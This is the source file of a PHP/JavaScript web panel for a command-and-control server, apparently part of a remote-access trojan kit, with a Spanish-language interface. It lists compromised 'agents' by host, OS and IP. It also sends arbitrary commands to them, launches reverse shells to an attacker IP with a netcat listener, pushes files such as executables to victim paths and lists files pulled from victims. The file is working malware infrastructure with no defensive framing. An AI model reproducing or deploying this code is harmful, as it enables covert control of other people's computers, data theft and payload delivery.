<?php
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/database.php';
db_init();
$auth = C2_PASS;
?><!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>C2 - HIDDEN GATE</title>
<script src="https://unpkg.com/reicon@latest/cdn/reicon.min.js"></script>
<style>
:root {
    --bg: #0b0e14;
    --surface: #111822;
    --border: #1e2a3a;
    --accent: #00d4aa;
    --accent-dim: #009977;
    --text: #d0d8e0;
    --text-dim: #6a7a8a;
    --red: #ff4466;
    --orange: #ff8844;
    --blue: #44aaff;
    --yellow: #ffcc44;
}
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI','Fira Code',monospace;background:var(--bg);color:var(--text);font-size:14px}
.header{background:var(--surface);border-bottom:1px solid var(--border);padding:12px 24px;display:flex;align-items:center;justify-content:space-between}
.header h1{font-size:18px;font-weight:700;color:var(--accent);letter-spacing:1px}
.header h1 span{color:var(--text-dim);font-weight:400}
.auth-row{display:flex;gap:8px;align-items:center}
.auth-row input{background:#000;border:1px solid var(--border);color:var(--text);padding:5px 10px;font-family:monospace;font-size:12px;width:220px;border-radius:3px}
.auth-row input:focus{border-color:var(--accent);outline:none}
.btn{background:var(--accent);color:#000;border:none;padding:5px 14px;cursor:pointer;font-family:inherit;font-size:12px;font-weight:600;border-radius:3px;transition:.15s}
.btn:hover{filter:brightness(1.15)}
.btn-sm{padding:3px 10px;font-size:11px}
.btn-orange{background:var(--orange);color:#000}
.btn-red{background:var(--red);color:#fff}
.btn-blue{background:var(--blue);color:#000}
.btn-ghost{background:transparent;border:1px solid var(--border);color:var(--text)}
.btn-ghost:hover{border-color:var(--accent);color:var(--accent)}
.container{display:grid;grid-template-columns:1fr 1fr;gap:20px;padding:20px 24px}
.card{background:var(--surface);border:1px solid var(--border);border-radius:6px;overflow:hidden}
.card-header{padding:12px 16px;border-bottom:1px solid var(--border);display:flex;align-items:center;justify-content:space-between}
.card-header h2{font-size:13px;font-weight:600;text-transform:uppercase;letter-spacing:.5px;color:var(--accent)}
.card-header .badge{background:var(--accent-dim);color:#fff;font-size:10px;padding:2px 8px;border-radius:10px}
.card-body{padding:14px 16px}
table{width:100%;border-collapse:collapse;font-size:13px}
thead th{text-align:left;padding:8px 10px;border-bottom:2px solid var(--border);color:var(--text-dim);font-size:11px;text-transform:uppercase;letter-spacing:.5px;font-weight:600}
tbody tr{border-bottom:1px solid var(--border);cursor:pointer;transition:.1s}
tbody tr:hover{background:rgba(0,212,170,.05)}
tbody tr.selected{background:rgba(0,212,170,.12);border-left:3px solid var(--accent)}
tbody td{padding:8px 10px;vertical-align:middle}
.status-dot{display:inline-block;width:8px;height:8px;border-radius:50%;margin-right:6px}
.status-on{background:var(--accent);box-shadow:0 0 6px var(--accent)}
.status-off{background:var(--red);box-shadow:0 0 6px var(--red)}
.agent-name{font-weight:600;color:var(--accent)}
.agent-info{font-size:11px;color:var(--text-dim);margin-top:2px}
.empty{color:var(--text-dim);text-align:center;padding:30px 0;font-size:13px}
.flex{display:flex;gap:10px;flex-wrap:wrap}
.flex-grow{flex:1}
.gap-sm{gap:6px}
.mb-8{margin-bottom:8px}
.mt-8{margin-top:8px}
input,select,textarea{background:#0b0e14;border:1px solid var(--border);color:var(--text);padding:6px 10px;font-family:inherit;font-size:12px;border-radius:3px;width:100%}
input:focus,select:focus,textarea:focus{border-color:var(--accent);outline:none}
select option{background:var(--surface);color:var(--text)}
textarea{resize:vertical;min-height:50px}
label{font-size:11px;color:var(--text-dim);display:block;margin-bottom:3px;text-transform:uppercase;letter-spacing:.5px}
#output{background:#060910;border:1px solid var(--border);border-radius:4px;padding:12px;min-height:260px;max-height:400px;overflow-y:auto;font-size:12px;line-height:1.6;white-space:pre-wrap;font-family:'Fira Code',monospace}
#output .prompt{color:var(--accent)}
#output .input-line{color:var(--yellow)}
#output .output-line{color:var(--text)}
#fileList{max-height:180px;overflow-y:auto}
#fileList .file-item{display:flex;justify-content:space-between;padding:5px 8px;border-bottom:1px solid var(--border);font-size:12px;border-radius:2px}
#fileList .file-item:hover{background:rgba(255,255,255,.02)}
#fileList .file-item .name{color:var(--accent)}
#fileList .file-item .size{color:var(--text-dim);font-size:11px}

/* Tabs for right card */
.tab-bar{display:flex;gap:2px;border-bottom:1px solid var(--border);margin-bottom:12px}
.tab{background:transparent;border:none;border-bottom:2px solid transparent;color:var(--text-dim);padding:8px 14px;font-size:12px;cursor:pointer;font-family:inherit;transition:.15s}
.tab:hover{color:var(--text)}
.tab.active{color:var(--accent);border-bottom-color:var(--accent)}
.tab-content{display:none}
.tab-content.active{display:block}

/* Log entry styling */
#logs{font-size:12px;line-height:1.5;font-family:'Fira Code',monospace}
.log-entry{padding:6px 8px;border-bottom:1px solid var(--border);border-radius:2px;margin:2px 0}
.log-entry:hover{background:rgba(255,255,255,.02)}
.log-entry .hdr{display:flex;justify-content:space-between;align-items:center}
.log-entry .hdr .type{font-size:10px;background:var(--border);padding:1px 6px;border-radius:3px}
.log-entry .hdr .time{font-size:10px;color:var(--text-dim)}
.log-entry .cmd-text{color:var(--yellow);display:block;margin-top:3px}
.log-entry .cmd-resp{color:var(--text-dim);display:block;margin-top:2px;max-height:60px;overflow:hidden;word-break:break-word}
.log-entry .type-cmd{color:var(--accent)}
.log-entry .type-dir{color:var(--blue)}
.log-entry .type-upload{color:var(--orange)}
.log-entry .type-download{color:var(--blue)}
.log-entry .type-revshell{color:var(--red)}
.log-entry .status-pending{opacity:0.5}
</style>
</head>
<body>

<div class="header">
    <h1><re-icon icon="eye-scan"></re-icon> C2 <span>· HIDDEN GATE</span></h1>
    <div class="auth-row">
        <input type="text" id="c2auth" value="<?=htmlspecialchars($auth)?>" placeholder="Auth token">
        <button class="btn btn-sm" onclick="loadAgents()">⟳</button>
    </div>
</div>

<div class="container">

<!-- LEFT COLUMN -->
<div>
    <div class="card">
        <div class="card-header">
            <h2>Agentes</h2>
            <span class="badge" id="agentCount">0</span>
        </div>
        <div class="card-body" style="padding:0">
            <table>
                <thead>
                    <tr>
                        <th style="width:40px">#</th>
                        <th>Nombre</th>
                        <th style="width:100px">IP</th>
                        <th style="width:80px">Estado</th>
                        <th style="width:60px">Online</th>
                    </tr>
                </thead>
                <tbody id="agents-body">
                    <tr><td colspan="5" class="empty">Cargando agentes...</td></tr>
                </tbody>
            </table>
        </div>
    </div>

    <div class="card mt-8" id="cmdCard">
        <div class="card-header">
            <h2 id="selectedAgent">◈ Terminal</h2>
        </div>
        <div class="card-body">
            <div class="tab-bar" id="tabBar">
                <button class="tab active" data-tab="tab-cmd">Comandos</button>
                <button class="tab" data-tab="tab-rev">Reverse Shell</button>
                <button class="tab" data-tab="tab-upload">Subir</button>
                <button class="tab" data-tab="tab-files">Archivos</button>
            </div>

            <div id="tab-cmd" class="tab-content active">
                <div class="flex gap-sm mb-8">
                    <select id="cmdType" style="width:160px;flex:0 0 auto">
                        <option value="cmd">CMD</option>
                        <option value="dir">Listar Directorio</option>
                    </select>
                    <div class="flex-grow" style="display:flex;gap:6px">
                        <input type="text" id="cmdInput" placeholder="comando..." style="flex:1">
                        <button class="btn" onclick="sendCmd()">Ejecutar</button>
                    </div>
                </div>
                <div id="output"><span style="color:var(--text-dim)">Selecciona un agente para comenzar</span></div>
            </div>

            <div id="tab-rev" class="tab-content">
                <label>Reverse Shell - IP y puerto del atacante</label>
                <div class="flex gap-sm mb-8">
                    <input type="text" id="revIP" placeholder="IP atacante" style="flex:1">
                    <input type="text" id="revPort" placeholder="Puerto" style="width:90px;flex:0 0 auto">
                    <button class="btn btn-orange" onclick="sendRevShell()">Conectar</button>
                </div>
                <div style="color:var(--text-dim);font-size:11px">Requiere netcat / nc listening en la máquina atacante</div>
            </div>

            <div id="tab-upload" class="tab-content">
                <label>Subir archivo al agente</label>
                <div class="flex gap-sm mb-8">
                    <input type="text" id="upFile" placeholder="ruta destino remota (ej: C:\Users\target\file.exe)" style="flex:1">
                    <input type="file" id="upData" style="width:auto;flex:0 0 auto">
                    <button class="btn btn-blue" onclick="uploadFile()">Subir</button>
                </div>
            </div>

            <div id="tab-files" class="tab-content">
                <label>Archivos descargados del agente</label>
                <div id="fileList"><span style="color:var(--text-dim);font-size:12px">Selecciona un agente</span></div>
            </div>
        </div>
    </div>
</div>

<!-- RIGHT COLUMN -->
<div>
    <div class="card" style="min-height:300px">
        <div class="card-header">
            <h2>Registros</h2>
            <div class="flex gap-sm" style="gap:4px">
                <span class="badge" id="logCount">0</span>
                <button class="btn btn-sm btn-ghost" onclick="clearLogs()" style="font-size:10px">Limpiar</button>
            </div>
        </div>
        <div class="card-body">
            <div class="tab-bar">
                <button class="tab active" data-tab="tab-logs">Logs</button>
                <button class="tab" data-tab="tab-history">Historial</button>
            </div>
            <div id="tab-logs" class="tab-content active" style="max-height:400px;overflow-y:auto">
                <div id="logs"><span style="color:var(--text-dim)">Esperando selección de agente...</span></div>
            </div>
            <div id="tab-history" class="tab-content" style="max-height:400px;overflow-y:auto">
                <div id="history"><span style="color:var(--text-dim)">Selecciona un agente para ver su historial</span></div>
            </div>
        </div>
    </div>
</div>

</div>

<script>
let currentAgentId = 0;
let currentAgentName = '';
let pollTimer = null;
let logCounter = 0;

const AUTH = () => document.getElementById('c2auth').value.trim();

async function apiGet(params) {
    const p = new URLSearchParams(params);
    const r = await fetch('api.php?' + p.toString());
    return r.text();
}

function timeAgo(dt) {
    const diff = Math.floor((new Date() - new Date(dt.replace(' ','T'))) / 1000);
    if (diff < 0) return '0s';
    if (diff < 60) return diff + 's';
    if (diff < 3600) return Math.floor(diff/60) + 'm';
    return Math.floor(diff/3600) + 'h';
}

function htmlEsc(s) {
    if (!s) return '';
    return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;').replace(/'/g,'&#39;');
}

function addLog(type, cmd, resp, status, time) {
    const container = document.getElementById('logs');
    const noLogs = container.querySelector('.empty');
    if (noLogs) noLogs.remove();

    const respShort = resp ? resp.substring(0,400) : '';
    const entry = document.createElement('div');
    entry.className = 'log-entry ' + (status === 'pending' ? 'status-pending' : '');
    entry.innerHTML = `
        <div class="hdr">
            <span class="type type-${htmlEsc(type||'cmd')}">${htmlEsc(type||'cmd')}</span>
            <span class="time">${time || ''}</span>
        </div>
        <span class="cmd-text">${htmlEsc(cmd).substring(0,140)}</span>
        <span class="cmd-resp">${status === 'pending' ? '⏳ pendiente...' : (respShort ? htmlEsc(respShort) : '')}</span>
    `;
    container.prepend(entry);
    document.getElementById('logCount').textContent = ++logCounter;
}

function clearLogs() {
    document.getElementById('logs').innerHTML = '<span class="empty" style="color:var(--text-dim);text-align:center;display:block;padding:20px">Sin registros</span>';
    document.getElementById('logCount').textContent = '0';
    logCounter = 0;
}

async function loadAgents() {
    const raw = await apiGet({action:'list_agents', auth:AUTH()});
    try {
        const agents = JSON.parse(raw);
        const tbody = document.getElementById('agents-body');
        document.getElementById('agentCount').textContent = agents.length;
        if (agents.length === 0) {
            tbody.innerHTML = '<tr><td colspan="5" class="empty">No hay agentes conectados</td></tr>';
            return;
        }
        tbody.innerHTML = agents.map(a => `
            <tr class="${a.id==currentAgentId?'selected':''}" data-id="${a.id}" data-name="${htmlEsc(a.name)}" onclick="selectAgent(${a.id},'${htmlEsc(a.name)}')">
                <td style="color:var(--text-dim);font-size:11px">${a.id}</td>
                <td>
                    <div class="agent-name">${htmlEsc(a.name)}</div>
                    <div class="agent-info">${htmlEsc(a.hostname||'?')} · ${htmlEsc(a.os_info||'?')}</div>
                </td>
                <td style="font-size:12px">${htmlEsc(a.ip_address||'?')}</td>
                <td>
                    <span class="status-dot ${a.status=='connected'?'status-on':'status-off'}"></span>
                    <span style="font-size:11px">${a.status}</span>
                </td>
                <td style="font-size:10px;color:var(--text-dim)">${a.last_checkin ? timeAgo(a.last_checkin) : ''}</td>
            </tr>
        `).join('');
        return agents;
    } catch(e) {
        document.getElementById('agents-body').innerHTML = '<tr><td colspan="5" class="empty" style="color:var(--red)">Error: ' + htmlEsc(raw) + '</td></tr>';
        return [];
    }
}

function selectAgent(id, name) {
    currentAgentId = id;
    currentAgentName = name;
    document.getElementById('selectedAgent').textContent = '◈ ' + name;

    document.querySelectorAll('#agents-body tr').forEach(tr => tr.classList.remove('selected'));
    document.querySelector(`#agents-body tr[data-id="${id}"]`)?.classList.add('selected');

    document.getElementById('output').innerHTML = '<span class="prompt">[+]</span> Conectado a <strong>' + htmlEsc(name) + '</strong>\n';
    addLog('info', 'Conectado a ' + name, '', 'completed', new Date().toLocaleTimeString());

    if (pollTimer) clearInterval(pollTimer);
    loadHistory();
    loadFiles();
    pollTimer = setInterval(() => { loadHistory(); }, 3000);
}

// Tab switching
document.querySelectorAll('.tab').forEach(tab => {
    tab.addEventListener('click', function() {
        document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
        document.querySelectorAll('.tab-content').forEach(t => t.classList.remove('active'));
        this.classList.add('active');
        document.getElementById(this.dataset.tab).classList.add('active');
    });
});

async function sendCmd() {
    if (!currentAgentId) { alert('Selecciona un agente primero'); return; }
    const cmd = document.getElementById('cmdInput').value;
    let type = document.getElementById('cmdType').value;
    if (!cmd) return;
    await apiGet({action:'send_cmd', auth:AUTH(), agent_id:currentAgentId, cmd, type});
    document.getElementById('cmdInput').value = '';
    const out = document.getElementById('output');
    out.innerHTML += '<span class="input-line">→ [' + type + '] ' + htmlEsc(cmd) + '</span>\n';
    out.scrollTop = out.scrollHeight;
    addLog(type, cmd, '', 'pending', new Date().toLocaleTimeString());
    setTimeout(loadHistory, 600);
}

function sendRevShell() {
    if (!currentAgentId) { alert('Selecciona un agente'); return; }
    const ip = document.getElementById('revIP').value.trim();
    const port = document.getElementById('revPort').value.trim();
    if (!ip || !port) { alert('IP y Puerto requeridos'); return; }
    const cmd = 'revshell;' + ip + ';' + port;
    apiGet({action:'send_cmd', auth:AUTH(), agent_id:currentAgentId, cmd, type:'revshell'});
    document.getElementById('output').innerHTML += '<span class="input-line">→ [revshell] ' + htmlEsc(ip) + ':' + htmlEsc(port) + '</span>\n';
    addLog('revshell', 'revshell ' + ip + ':' + port, '', 'pending', new Date().toLocaleTimeString());
}

async function loadHistory() {
    if (!currentAgentId) return;
    const raw = await apiGet({action:'get_agent_cmds', auth:AUTH(), id:currentAgentId});
    try {
        const cmds = JSON.parse(raw);
        const histDiv = document.getElementById('history');
        if (!cmds.length) {
            histDiv.innerHTML = '<span style="color:var(--text-dim)">Sin comandos aún</span>';
            return;
        }
        histDiv.innerHTML = cmds.map(c => `
            <div class="log-entry ${c.status === 'pending' ? 'status-pending' : ''}">
                <div class="hdr">
                    <span class="type type-${htmlEsc(c.type||'cmd')}">${htmlEsc(c.type||'cmd')}</span>
                    <span class="time">${c.created||''}</span>
                </div>
                <span class="cmd-text">${htmlEsc(c.command).substring(0,140)}</span>
                <span class="cmd-resp">${c.response ? htmlEsc(c.response).substring(0,400) : (c.status=='pending' ? '⏳ pendiente...' : '')}</span>
            </div>
        `).join('');

        // Update logs with new completed commands
        const lastDone = cmds.find(c => c.status == 'completed' && c.response);
        if (lastDone) {
            const out = document.getElementById('output');
            const already = out.innerHTML.includes(lastDone.response?.substring(0,40));
            if (lastDone.response && !already) {
                out.innerHTML += '<span class="output-line">← ' + htmlEsc(lastDone.response.substring(0,500)) + '</span>\n';
                out.scrollTop = out.scrollHeight;
            }
            // Check if this cmd is already in logs
            const logsDiv = document.getElementById('logs');
            const logEntries = logsDiv.querySelectorAll('.log-entry');
            let found = false;
            logEntries.forEach(e => {
                if (e.textContent.includes(lastDone.command?.substring(0,30))) found = true;
            });
            if (!found) {
                addLog(lastDone.type, lastDone.command, lastDone.response, lastDone.status, lastDone.responded || lastDone.created);
            }
        }
    } catch(e) {}
}

async function loadFiles() {
    if (!currentAgentId) {
        document.getElementById('fileList').innerHTML = '<span style="color:var(--text-dim);font-size:12px">Selecciona un agente</span>';
        return;
    }
    const raw = await apiGet({action:'list_files', auth:AUTH(), id:currentAgentId});
    try {
        const files = JSON.parse(raw);
        const div = document.getElementById('fileList');
        if (!files.length) {
            div.innerHTML = '<span style="color:var(--text-dim);font-size:12px">Sin archivos descargados</span>';
            return;
        }
        div.innerHTML = files.map(f => `
            <div class="file-item">
                <span class="name">${htmlEsc(f.file_name)}</span>
                <span class="size">${f.file_size} B</span>
            </div>
        `).join('');
    } catch(e) {
        document.getElementById('fileList').innerHTML = '<span style="color:var(--red);font-size:12px">Error al cargar archivos</span>';
    }
}

async function uploadFile() {
    if (!currentAgentId) { alert('Selecciona un agente'); return; }
    const fileInput = document.getElementById('upData');
    const remotePath = document.getElementById('upFile').value || ('upload_' + (fileInput.files[0]?.name || 'file.bin'));
    if (!fileInput.files[0]) { alert('Selecciona un archivo local'); return; }
    const reader = new FileReader();
    reader.onload = async function(e) {
        const bytes = new Uint8Array(e.target.result);
        let binary = '';
        for (let i = 0; i < bytes.length; i++) binary += String.fromCharCode(bytes[i]);
        const b64 = btoa(binary);
        const cmd = 'upload;' + remotePath + ';' + b64;
        await apiGet({action:'send_cmd', auth:AUTH(), agent_id:currentAgentId, cmd, type:'upload'});
        const out = document.getElementById('output');
        out.innerHTML += '<span class="input-line">↑ upload: ' + htmlEsc(remotePath) + ' (' + bytes.length + ' bytes)</span>\n';
        out.scrollTop = out.scrollHeight;
        addLog('upload', 'upload;' + remotePath, bytes.length + ' bytes enviados', 'pending', new Date().toLocaleTimeString());
        document.getElementById('upFile').value = '';
        document.getElementById('upData').value = '';
    };
    reader.readAsArrayBuffer(fileInput.files[0]);
}

// Init
loadAgents();
setInterval(loadAgents, 10000);
</script>
</body>
</html>
